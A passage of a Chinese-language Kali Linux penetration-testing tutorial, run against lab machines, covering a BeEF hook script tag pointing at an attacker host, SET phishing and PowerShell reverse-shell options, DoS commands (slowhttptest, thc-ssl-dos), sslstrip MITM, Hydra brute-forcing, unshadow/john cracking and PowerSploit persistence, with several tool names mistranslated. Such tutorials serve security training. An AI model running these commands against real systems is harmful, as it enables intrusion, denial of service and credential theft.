<script src = "http://192.168.1.101:3000/hook.js" type = "text/javascript"></script> 
```

页面加载后，返回 `BeEF` 控制面板并单击左上角的“在线浏览器”。几秒钟后，您应该会看到您的 IP 地址弹出窗口，代表已连接的浏览器。将鼠标悬停在 IP 上将快速提供浏览器版本、操作系统以及安装的插件等信息。

![页面加载](img/8e29fb75c666b5fa8dcbeb0682633b13.png)

要远程运行该命令，请单击“拥有的”主机。然后，在命令上单击要执行的模块，最后单击“执行”。

![远程运行](img/2babd62ea6b4cfad816bbdfeb1d82282.png)

## Linux 漏洞利用建议器

考虑到 `Linux` 操作系统的发行版本 `“uname -r”`，它建议可能的漏洞利用。

要运行它，请输入以下命令 -

```
root@kali:/usr/share/linux-exploit-suggester# ./Linux_Exploit_Suggester.pl -k 3.0.0
```

`3.0.0` 是我们要利用的 `Linux` 操作系统的内核版本。

![内核版本](img/ff47c30015ac28556fbca2e1254038c6.png)

# Kali Linux - 取证工具

在本章中，我们将了解 Kali Linux 中可用的取证工具。

## p0f

`p0f` 是一种工具，即使有问题的设备位于数据包防火墙后面，也可以通过检查捕获的数据包来识别目标主机的操作系统。`P0f` 不会产生任何额外的直接或间接网络流量；没有名字查找；没有神秘的探测器；没有 `ARIN` 查询；没有什么。在高级用户手中，`P0f` 可以检测防火墙的存在、`NAT` 使用以及负载均衡器的存在。

在终端中输入 `“p0f – h”` 看看如何使用，你会得到以下结果。

![目标主机](img/676cd84297391fa47587fc1ae7810c4f.png)

![高级用户](img/384c9faf6dc4d661d1df882d72af362c.png)

它甚至会列出可用的接口。

![可用接口](img/e03f7d44f67ed51a40c4b296bff1e501.png)

然后，键入以下命令：`“p0f –i eth0 –p -o 文件名”`。

其中参数 `“-i”` 是接口名称，如上所示。`“-p”` 表示处于混杂模式。`“-o”` 表示输出将保存在文件中。

![命令类型](img/86b6137054e505fa2c53f0cf2ac8ff78.png)

打开地址为 `192.168.1.2` 的网页

![网页地址](img/93005b227481b3679e513fb296f2f207.png)

从结果中，您可以观察到 `Web` 服务器使用的是 `apache 2.x`，操作系统是 `Debian`。

## pdf解析器

`pdf-parser` 是一个解析 `PDF` 文档以识别所分析的 `pdf` 文件中使用的基本元素的工具。它不会呈现 `PDF` 文档。不建议将其用于 `PDF` 解析器的教科书案例，但它可以完成工作。通常，这用于您怀疑其中嵌入了脚本的 `pdf` 文件。

命令是 -

```
pdf-parser  -o 10 filepath
```

其中 `-o` 是对象的数量。

![数字对象](img/988cf46aac02005ba7b958db3e40f7e4.png)

正如您在下面的屏幕截图中看到的，`pdf` 文件打开了一个 `CMD` 命令。

![命令命令](img/cf30959f05805d6c74f96e4c02c931e5.png)

## 杜普齐拉

`Dumpzilla` 应用程序是用 `Python 3.x` 开发的，目的是提取 `Firefox`、`Iceweasel` 和 `Seamonkey` 浏览器的所有取证有趣信息进行分析。

### 解救

它将数据从一个文件或块设备（硬盘、`CDROM` 等）复制到另一个文件或块设备，在发生读取错误时尝试首先抢救好的部分。

`ddrescue` 的基本操作是全自动的。也就是说，您不必等待错误、停止程序、从新位置重新启动程序等。

如果使用 `ddrescue` 的 `mapfile` 功能，数据会被非常有效地拯救（只读取需要的块）。此外，您可以随时中断救援并稍后在同一点恢复救援。映射文件是 `ddrescue` 有效性的重要组成部分。除非您知道自己在做什么，否则请使用它。

命令行是 -

```
dd_rescue infilepath  outfilepath
```

参数 `“-v”` 表示详细。`“/dev/sdb”` 是要救援的文件夹。`img 文件` 是恢复的图像。

![恢复图像](img/fca0383fe009978a1059ab8cdb62fba1.png)

## 直方图

它是另一种用于恢复文件的取证工具。它也有一个 `GUI`。要打开它，请在终端中输入 `“dff-gui”` ，然后将打开以下 `Web GUI`。

![DFF图形用户界面](img/ef11dc93fac0e0636717ec13db329c53.png)

单击文件→“打开证据”。

![公开证据](img/79d7ef817cf9d46608779322e408e277.png)

将打开下表。选中 `“Raw format”`，然后单击 `“+”` 选择要恢复的文件夹。

![原始格式](img/b41d387159318f164ac0d1afc6f5d244.png)

然后，您可以浏览窗格左侧的文件以查看已恢复的内容。

![浏览文件](img/4b69ba57dc0805ab71466fc6f56f18c6.png)

# Kali Linux - 社会工程

在本章中，我们将了解 Kali Linux 中使用的社会工程工具。

## 社会工程工具包的使用

`Social -Engineer Toolkit` (`SET`) 是一个专为社会工程设计的开源渗透测试框架。`SET` 有许多自定义攻击向量，可让您在短时间内发起可信的攻击。此类工具利用人类 `Behave` 来诱骗他们进入攻击向量。

让我们学习如何使用社会工程师工具包。

`步骤 1` - 要打开 `SET`，请转到应用程序 → 社会工程工具 → 单击 `“SET”` 社会工程工具。

![社会工程工具](img/39f6b4dc6221ec367a1052512c9e9c59.png)

`步骤 2` - 它将询问您是否同意使用条款。输入 `“y”`，如以下屏幕截图所示。

![Y型](img/6cabdca9c6c3085be90fefeec943d1d3.png)

`步骤 3` - 以下屏幕截图中显示的大多数菜单都是不言自明的，其中最重要的是第 1 个“社会工程攻击”。

![自我解释](img/18ce0f7a0b94ac84dc25063d2b0bde48.png)

`步骤 4` - 输入 `“1”` → `Enter`。将打开一个子菜单。如果再次按 `Enter` 按钮，您将看到每个子菜单的说明。

鱼叉式网络钓鱼模块允许您专门制作电子邮件，并将其附加 `FileFormat 恶意` 负载发送给目标受害者。例如，发送恶意 `PDF` 文档，如果受害者打开该文档，就会危害系统。如果您想欺骗您的电子邮件地址，请确保安装了 `“Sendmail”` (`apt-get install sendmail`) 并将 `config/set_config SENDMAIL=OFF` 标志更改为 `SENDMAIL=ON`。

鱼叉式网络钓鱼攻击有两种选择 -

*   执行群发电子邮件攻击
*   创建文件格式有效负载和社会工程模板

第一个是让 `SET` 为您做所有事情（选项 1），第二个是创建您自己的 `FileFormat` 有效负载并在您自己的攻击中使用它。

![第三者](img/1d469ec34e0d03f2cda38013fb59e5e8.png)

输入 `“99”` 返回主菜单，然后输入 `“2”` 进入“Web 攻击向量”。

`Web` 攻击模块是一种利用多种基于 `Web` 的攻击来危害目标受害者的独特方法。如果受害者点击链接，则使用此模块对受害者执行网络钓鱼攻击。一旦他们点击链接，就可能发生各种各样的攻击。

![多重攻击](img/4bf64a24e974e3f8920fb23dea265dd3.png)

输入 `“99”` 返回主菜单，然后输入 `“3”`。

具有感染性的 `USB/CD/DVD` 模块将创建一个 `autorun.inf` 文件和一个 `Metasploit` 负载。有效负载和自动运行文件被刻录或复制到 `USB` 上。当 `DVD/USB/CD` 插入受害者的机器时，它将触发自动运行功能（如果启用了自动运行），并有望危及系统。您可以选择您想要使用的攻击媒介：文件格式错误或直接可执行文件。

以下是传染性媒体生成器的选项。

*   文件格式漏洞
*   标准 `Metasploit` 可执行文件

![传染性](img/d877a86ec1bfb817983a1f411242d333.png)

输入 `“99”` 返回主菜单。然后，输入 `“4”` 进入“Web 攻击向量”。

创建有效负载和侦听器是创建 `Metasploit` 有效负载的简单方法。它将为您导出 `exe` 文件并生成一个侦听器。您需要说服受害者下载 `exe` 文件并执行它来获取 `shell`。

![创建有效负载](img/3e7a49dd156ef9992b5e69c786f4e09b.png)

输入 `“99”` 返回主菜单，然后输入 `“5”` 进入“Web 攻击向量”。

![网络攻击向量](img/c0ae393bbe65caf13b608d10fd9dd494.png)

群发邮件攻击将允许您向受害者发送多封电子邮件并自定义消息。群发电子邮件程序有两个选项；第一种是将电子邮件发送到单个电子邮件地址。第二个选项允许您导入包含所有收件人电子邮件的列表，它会将您的邮件发送给该列表中任意数量的人。

*   电子邮件攻击单一电子邮件地址
*   电子邮件攻击群发邮件程序

输入 `“99”` 返回主菜单，然后输入 `“9”` 进入“Powershell Attack Vector”。

![电源外壳](img/9c7c5547021c703e4b838429ac355284.png)

`Powershell` 攻击向量模块允许您创建 `PowerShell` 特定攻击。这些攻击允许您使用 `PowerShell`，默认情况下，所有操作系统 `Windows Vista` 及更高版本都提供 `PowerShell`。`PowerShell` 为部署有效负载和执行预防性技术不会触发的功能提供了卓有成效的环境。

*   `Powershell` 字母数字 `Shellcode` 注入器
*   `Powershell` 反向 `Shell`
*   `Powershell` 绑定 `Shell`
*   `Powershell` 转储 `SAM` 数据库

# Kali Linux - 压力工具

压力工具用于创建 DoS 攻击或为不同的应用程序创建压力测试，以便为未来采取适当的措施。

所有压力测试工具都可以在应用程序→02-漏洞分析→压力测试中找到。

![漏洞分析](img/8ffeace7d4572a7532160be06cf2584c.png)

所有压力测试将在 IP 为 `192.168.1.102` 的 metsploitable 机器上完成

![压力测试](img/99871e707a0881ee55c928da2c275c26.png)

## 慢速http测试

Slowhttptest是DoS攻击工具之一。它特别使用HTTP协议与服务器连接并保持CPU和RAM等资源的繁忙。让我们详细看看如何使用它并解释它的功能。

要打开slowhttptest，首先打开终端并输入`slowhttptest –parameters`。

您可以输入`slowhttptest –h`来查看您需要使用的所有参数。如果您收到输出“找不到命令”，您必须首先输入`apt-get install Slowhttptest`。

![显示 Http 测试](img/1268d5e9b305c9e8f570b58071494eb0.png)

![找不到命令](img/c9fccafd3924676f22a1f8b6a84e4bfe.png)

然后安装后，再次输入`slowhttptest –h`

![慢速头球](img/a66752cdbee6c727ca9a96e158d64fd7.png)

输入以下命令 -

```
slowhttptest -c 500 -H -g -o outputfile -i 10 -r 200 -t GET –u 
http://192.168.1.202/index.php -x 24 -p 2
```

在哪里，

*   `(-c 500)` = 500 个连接
*   `(-H)` = Slowloris 模式
*   `-g` = 生成统计数据
*   `-o 输出文件` = 输出文件名
*   `-i 10` = 使用10秒等待数据
*   `-r 200` = 200 个连接 `-t GET` = GET 请求
*   `-u http://192.168.1.202/index.php` = 目标网址
*   `-x 24` = 最大长度 24 字节
*   `-p 2` = 2 秒超时

![时间 秒数](img/1ea6fe3ffddf932f57ee4c298c6520c8.png)

测试开始后，输出将如以下屏幕截图所示，您可以在其中注意到该服务可用。

![测试开始](img/123971c6a13ab10d6d87953d8b564823.png)

一段时间后，287 连接处的服务出现故障。这意味着服务器最多可以处理 287 个 HTTP 连接。

![联系](img/5950cd19f38895b6a85460b6d91fdfba.png)

## 邀请洪水

Inviteflood 是通过 UDP/IP 泛洪的 SIP/SDP INVITE 消息。它可以在各种 Linux 发行版上执行。它通过发送多个 INVITE 请求对 SIP 设备进行 DoS（拒绝服务）攻击。

要打开 Inviteflood，首先打开终端并输入`inviteflood –parameters`

如需帮助，您可以使用`inviteflood –h`

![邀请洪水](img/5307d7f54e29287e90d27f58a8018d08.png)

接下来，您可以使用以下命令 -

```
inviteflood eth0 target_extension  target_domain target_ip number_of_packets
```

在哪里，

*   `target_extension` 是 2000
*   `目标域` 是 192.168.xx
*   `target_ip` 是 192.168.xx
*   `number_of_packets` 为 1
*   `-a` 是SIP帐户的别名

![目标执行](img/bfbed2f9186f11ca333bd6b0861b9ea8.png)

## 雅克斯洪水

Iaxflood 是一种 VoIP DoS 工具。要打开它，请在终端中输入`iaxflood sourcename destinationname numpackets`。

要了解如何使用，请输入`iaxflood –h`

![雅克斯洪水](img/ea2a781707559b5e3ea59ca0fa15d73a.png)

## thc-ssl-dos

THC-SSL-DOS是一个验证SSL性能的工具。建立安全的 SSL 连接需要服务器上的处理能力比客户端多 15 倍。THCSSL-DOS 通过使服务器超载并将其从互联网上删除来利用这种不对称特性。

以下是命令 -

```
thc-ssl-dos victimIP httpsport –accept
```

在这个例子中，它将是 -

```
thc-ssl-dos 192.168.1.1 443 –accept
```

其输出如下 -

![SSL 性能](img/51ab4f7afa5ecfe8430bcf1fc33d8dc3.png)

![SSL 错误](img/220b7ee4eb8dbc49a5cdaf1ca77587bf.png)

# Kali Linux - 嗅探和欺骗

嗅探工具的基本概念就像窃听一样简单，Kali Linux 有一些用于此目的的流行工具。在本章中，我们将了解 Kali 中可用的嗅探和欺骗工具。

## 打嗝套件

Burpsuite 可以用作浏览器和网络服务器之间的嗅探工具，以查找网络应用程序使用的参数。

要打开 Burpsuite，请转到应用程序 → Web 应用程序分析 → burpsuite。

![网络分析](img/fca2d73c01180af8f120399e001d5849.png)

为了设置嗅探，我们将 burpsuite 配置为代理。为此，请转到`选项`，如以下屏幕截图所示。选中如图所示的框。

在这种情况下，代理 IP 将为 `127.0.0.1`，端口为 `8080`。

![代理服务器的IP](img/c71c464f5ef8108ce5c7f9e007ef33c3.png)

然后配置浏览器代理，即burpsuite机器的IP和端口。

![配置浏览器](img/b20dc59004b0075487fb6321f7e77227.png)

要开始拦截，请转到代理→拦截→单击“拦截已打开”。

继续在您想要查找用于测试漏洞的参数的网页上导航。

![截距](img/5dfeb6012c59f5d112ce7a3fcd509957.png)

在本例中，它是 IP `192.168.1.102` 的 Metasploitable 机器

![机器IP](img/d29e44507207bbb6a2c05a2bd7d75ae3.png)

转到“HTTP 历史记录”。在下面的屏幕截图中，红色箭头标记的线显示了最后一个请求。在 Raw 中，隐藏参数（例如会话 ID）和其他参数（例如用户名和密码）已用红色下划线表示。

![请求参数](img/1d739149f969bb3d66786f744b1d34bc.png)

## 米特普罗西

`mitmproxy`是一个支持 SSL 的中间人 HTTP 代理。它提供了一个控制台界面，允许动态检查和编辑流量。

要打开它，请转到终端并输入`mitmproxy -parameter`，要获取命令帮助，请输入`mitmproxy –h`。

![米特代理](img/974c2091a85de89bf90e5d75fe9ca337.png)

要启动 mitmproxy，请输入`mitmproxy –p portnumber`。在本例中，它是`mitmproxy –p 80`。

![端口号](img/410be09c9350c5fb03cceed477792090.png)

## Wireshark

Wireshark 是最好的数据包分析器之一。它对帧级别的数据包进行深入分析。您可以从其官方网页获取有关 Wireshark 的更多信息：[https://www.wireshark.org/](https://www.wireshark.org/)。在 Kali 中，可以使用以下路径找到它 - 应用程序→嗅探和欺骗→wireshark。

![Wireshark](img/fab70e8495c53040cbcca119a4bccb32.png)

单击wireshark后，将打开以下GUI。

![Wireshark图形用户界面](img/950219dcfa2bb6c37d97723c2618e2ab.png)

单击“开始”，将开始抓包，如下图所示。

![抓包](img/e7510059d62f9f6d8cad0ccc098818ee.png)

## 安全带

`sslstrip`是一种 MITM 攻击，它强制受害者的浏览器通过 HTTP 以纯文本方式进行通信，并且代理会修改来自 HTTPS 服务器的内容。为此，sslstrip 会“剥离”`https://` URL 并将其转换为`http://` URL。

要打开它，请转至应用程序 → 09-嗅探和欺骗 → 欺骗和 MITM → sslstrip。

![欺骗](img/501d1cc5dcb67c9695268619f67a71c8.png)

![应用中间人](img/e8e111b6c7bf397c521694bb46d146a4.png)

要进行设置，请写入将所有 80 端口通信转发到 8080。

![港口通讯](img/32215f39bb782045f490fcc069647325.png)

然后，启动所需端口的`sslstrip`命令。

![SSLtrip 命令](img/87ef9af0c2b0512b01b3d3839786e082.png)

# Kali Linux - 密码破解工具

在本章中，我们将了解Kali Linux中使用的重要密码破解工具。

## 九头蛇

Hydra是一个登录破解程序，支持多种协议攻击（Cisco AAA、Cisco auth、Cisco enable、CVS、FTP、HTTP(S)-FORM-GET、HTTP(S)-FORM-POST、HTTP(S)-GET、 HTTP(S)-HEAD、HTTP 代理、ICQ、IMAP、IRC、LDAP、MS-SQL、MySQL、NNTP、Oracle Listener、Oracle SID、PC-Anywhere、PC-NFS、POP3、PostgreSQL、RDP、Rexec、Rlogin 、Rsh、SIP、SMB(NT)、SMTP、SMTP 枚举、SNMP v1+v2+v3、SOCKS5、SSH（v1 和 v2）、SSHKEY、Subversion、Teamspeak (TS2)、Telnet、VMware-Auth、VNC 和 XMPP）。

要打开它，请转到应用程序 → 密码攻击 → 在线攻击 → Hydra。

![九头蛇](img/2b73cdef934435a04066e9c608a343e8.png)

它将打开终端控制台，如下面的屏幕截图所示。

![打开终端](img/3f9b8cb8af94defe1246eb742ce2b3c3.png)

在这种情况下，我们将暴力破解metasploitable机器的FTP服务，其IP为`192.168.1.101`

![暴力破解](img/009321a05c211738f6ae4960947df27f.png)

我们在 Kali 中创建了一个扩展名为“lst”的单词列表，路径为`usr\share\wordlist\metasploit`。

![分享词汇表](img/ee47a1d01ae421e2ff1c06fc6d1cc067.png)

命令如下 -

```
hydra -l /usr/share/wordlists/metasploit/user -P 
/usr/share/wordlists/metasploit/ passwords ftp://192.168.1.101 –V
```

其中`–V`是尝试时的用户名和密码

![九头蛇指挥部](img/5dbbcab939d29852418f0869fa89b55d.png)

如下图所示，找到用户名和密码为`msfadmin:msfadmin`

![管理员密码](img/5b2f47a97859bc86dd80916f715f806c.png)

## 约翰尼

`Johnny`是 John the Ripper 密码破解工具的 GUI。一般用于弱密码。

要打开它，请转到应用程序 → 密码攻击 → johnny。

![约翰尼](img/c5c98b8ea88210ca586ee25fa2d9de6a.png)

在这种情况下，我们将使用以下命令获取 Kali 机器的密码，并在桌面上创建一个文件。

![桌面](img/ab0d36147cbaa11fa4e5228c265be4e1.png)

单击“打开密码文件”→“确定”，所有文件将显示如下图所示。

![打开文件](img/b01d9dde8df94f4ccb089d4cae7c2bf0.png)

单击“开始攻击”。

![开始攻击](img/3870472a3ee8bd6c3a35594b8e8a6ce9.png)

攻击完成后，点击左侧面板中的“密码”，密码将变为无阴影。

![无阴影](img/b0e53739229e7c36f75ac6267fb3afef.png)

## 约翰

`john`是 Johnny GUI 的命令行版本。要启动它，请打开终端并输入`john`。

![消除阴影](img/a392881ae809e951552e3a616add4022.png)

如果取消密码隐藏，我们需要编写以下命令 -

```
root@kali:~# unshadow passwd shadow > unshadowed.txt
```

## 彩虹裂纹

RainbowCrack 软件通过彩虹表查找来破解哈希值。彩虹表是存储在硬盘上的普通文件。一般来说，Rainbow 表可以在网上购买或者可以使用不同的工具进行编译。

要打开它，请转到应用程序→密码攻击→单击“rainbowcrack”。

![彩虹裂纹](img/47a3dbe8b24892df4725ee1d88c29b3c.png)

破解哈希密码的命令是 -

```
rcrack path_to_rainbow_tables -f path_to_password_hash
```

## SQL字典

它是一个针对SQL Server的字典攻击工具，使用起来非常简单和基础。要打开它，请打开终端并输入`sqldict`。它将打开以下视图。

![sql字典](img/ec4f0ceb651ca4ca0aabc833b4938178.png)

在“目标 IP 服务器”下，输入保存 SQL 的服务器的 IP。在“目标帐户”下，输入用户名。然后加载带有密码的文件并单击“开始”直到完成。

## 哈希标识符

它是一种用于识别哈希类型的工具，意味着它们的用途。例如，如果我有一个 HASH，它可以告诉我它是 Linux 还是 Windows HASH。

![哈希标识符](img/d7ee89b4389928f0dcf8eb0c4a539f40.png)

上面的屏幕显示它可以是 MD5 哈希值，并且似乎是域缓存凭据。

# Kali Linux - 维护访问

在本章中，我们将看到 Kali 用来维持连接和访问被黑客攻击的机器（即使它再次连接和断开连接）的工具。

## 强力攻击

这是一个适用于 Windows 机器的工具。它在受害者机器上安装了 PowerShell。该工具可帮助黑客通过 PowerShell 连接受害者的计算机。

要打开它，请打开左侧的终端并键入以下命令进入 powersploit 文件夹 -

```
cd /usr/share/powersploit/
```

如果您输入`ls`，它将列出您在获得访问权限后可以下载并安装在受害者计算机中的所有 powersploit 工具。他们中的大多数都是根据他们的名字来解释名字的。

![强力攻击](img/484ff414c7245d3867a6c1e7378ab03f.png)

在受害者的计算机上下载此工具的一个简单方法是创建一个 Web 服务器，powersploit 工具允许使用以下命令轻松创建该服务器 -

```
python -m SimpleHTTPServer
```

![下载工具](img/139a9b77508a9ac1a50a1d9d33a98f80.png)

之后，如果您输入：`http://<Kali machine ip_address>:8000/` 以下